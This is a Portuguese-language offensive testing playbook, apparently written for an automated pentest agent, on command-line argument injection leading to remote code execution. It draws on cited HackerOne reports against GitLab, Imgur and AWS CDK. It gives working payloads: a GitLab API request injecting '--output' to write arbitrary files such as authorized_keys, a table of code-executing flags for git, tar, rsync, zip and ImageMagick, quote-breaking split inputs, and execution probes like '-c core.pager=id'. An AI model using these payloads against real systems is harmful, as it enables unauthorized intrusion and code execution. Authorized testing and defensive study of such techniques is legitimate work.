---
title: RCE — Injeção de argumento de linha de comando
tags: [rce, argument-injection, git, flag, gm-convert, curl, ffmpeg, oscommand, aws-cdk, output-flag]
upstream: hexbrainai.com (HackerOne #658013 GitLab, #653125 GitLab, #682442 GitLab, #212696 Imgur, #3637898 AWS VDP, #403417 Semrush)
---

# RCE — injeção de argumento de linha de comando

> A injeção de comando clássica (`;`, `|`) é barrada por `escapeshellcmd`. Mas
> quando o backend chama **um binário com flags** e o input vira **argumento**,
> você não precisa de shell: basta injetar uma **flag** que o binário respeite.
> Isso atravessa escapes porque não há metacaractere.

## Quando usar

- A aplicação roda ferramentas como `git`, `gm`/`convert`, `curl`, `tar`,
  `ffmpeg`, `aws`, `rsync`, `zip` e passa o input como argumento.
- Você viu `escapeshellcmd`/`escapeshellarg` no código e `;` não funciona.
- Um parâmetro começa com `-`/`--` ou controla um valor que vira `--flag=valor`.

## 1. O primitivo: flag maliciosa

GitLab #658013 (Search API `ref`):

```bash
curl --header "PRIVATE-TOKEN: $TOKEN" \
 'http://gitlab/api/v4/projects/4/search?scope=wiki_blobs&search=page&ref=--output=/tmp/file'
```

O backend executava:

```
git --git-dir .../x.wiki.git log --max-count=1 --output=/tmp/file
```

`--output=/tmp/file` **não** é metacaractere: é uma flag do `git log` que
escreve o commit em arquivo arbitrário. Escrevendo em
`/var/opt/gitlab/.ssh/authorized_keys`, o atacante ganhou **SSH como git** →
RCE. Mesmo padrão em #653125 e #682442 (Git flag injection).

## 2. Flags perigosas por binário

| Binário | Flag | Efeito |
|---|---|---|
| `git log`/`diff`/`grep` | `--output=FILE` | escreve em arquivo arbitrário |
| `git` | `--upload-pack=CMD`, `-c core.pager=CMD` | executa comando |
| `git` | `--exec-path=DIR` | carrega binário do seu diretório |
| `curl` | `-o FILE`, `--config FILE`, `-K FILE` | lê/escreve arquivo, carrega config |
| `gm convert`/`convert` | `-write FILE`, `%pipe%CMD` | escreve arquivo / executa (ImageTragick) |
| `tar` | `--checkpoint-action=exec=CMD` | executa comando |
| `rsync` | `-e CMD`, `--rsh=CMD` | executa shell remoto |
| `ffmpeg` | `-f`, `-i`, protocolos | SSRF/LFR (ver mídia) |
| `zip`/`unzip` | `-TT CMD` / paths | executa / traversal |

## 3. Fechar aspas para injetar flag (argument split)

Quando o input vai entre aspas, feche a aspa e injete a flag como novo argumento:

```
valor benigno" --output=/tmp/pwn "
valor" -write /tmp/pwn "
```

Imgur #212696: `escapeshellcmd` não escapa espaço, então `y=0 -write |ps${IFS}aux|...`
quebrou o `gm convert` em argumentos (`-write`, pipe).

## 4. Build/CI: `OsCommand` sem escape

AWS CDK #3637898: `NodejsFunction` monta `bash -c` com `echo '${data}'` a partir
do `package.json`; uma dependência com `"scripts"` malicioso injeta comando no
`cdk synth` (supply chain + argument injection). Sempre que um framework de
build concatena config em `bash -c` sem `posixShellEscape`, há injeção.

## 5. Diferenciar de command injection

| Sinal | Tipo |
|---|---|
| `;`/`|` funcionam | command injection (`rce-command-injection`) |
| `;` bloqueado, `--flag=valor` funciona | **argument injection** |
| input vira `--` + nome de opção | argument injection |
| precisa de espaço/quebra de aspa | argument injection com split |

## 6. Provar sem shell

Para argument injection a prova costuma ser **efeito em arquivo** ou execução
via flag:

```bash
# escrever arquivo único e lê-lo por outro caminho
ref=--output=/tmp/rce93471
# depois, ler /tmp/rce93471 via download/LFI/outro endpoint

# execução via flag (git)
-c core.pager=id
--upload-pack=id
```

Se a flag só escreve arquivo, prove com um arquivo de nome único e leia-o. Se a
flag executa (`core.pager`, `--checkpoint-action`), prove com `id`/OOB.

## Evidência mínima (`record_finding`)

- `endpoint` + `method` + o argumento injetado (a flag exata).
- `evidence`: o efeito — conteúdo do arquivo escrito (com canário) ou saída de
  `id` via flag de execução.
- `control_evidence`: mesmo input sem a flag (comportamento normal) e o comando
  reconstruído (ex.: a linha `git ... --output=...`).
- `contexto`: usuário/host que executou o binário.

## Cobertura (`record_coverage`)

- `binario` — qual ferramenta recebe o argumento?
- `flag` — qual flag foi aceita (`--output`, `-write`, `-c`, ...)?
- `split` — precisou fechar aspas/espaço?
- `efeito` — arquivo escrito? comando executado?
- `escape-presente` — havia `escapeshellcmd`/`escapeshellarg`?

## Falsos positivos e kill signals

- Flag aceita mas o binário a **ignora** (versão antiga/sem permissão).
- Arquivo escrito mas em diretório **sem efeito** (não controlável/ilegível).
- `--output` escreve mas você não consegue **ler** o arquivo → impacto limitado
  até encadear leitura.
- O input é sanitizado com allowlist de flags → sem injeção.
- Erro "unknown option" → a flag não existe naquela versão.

## Orçamento e parada

- Identifique o binário (pela string do comando/erro) antes de testar flags.
- Uma flag de escrita + leitura do arquivo já prova; não escale para RCE se o
  efeito de arquivo bastar para o impacto.
- Se a app usa allowlist estrita de argumentos, registre `protegido` e pare.
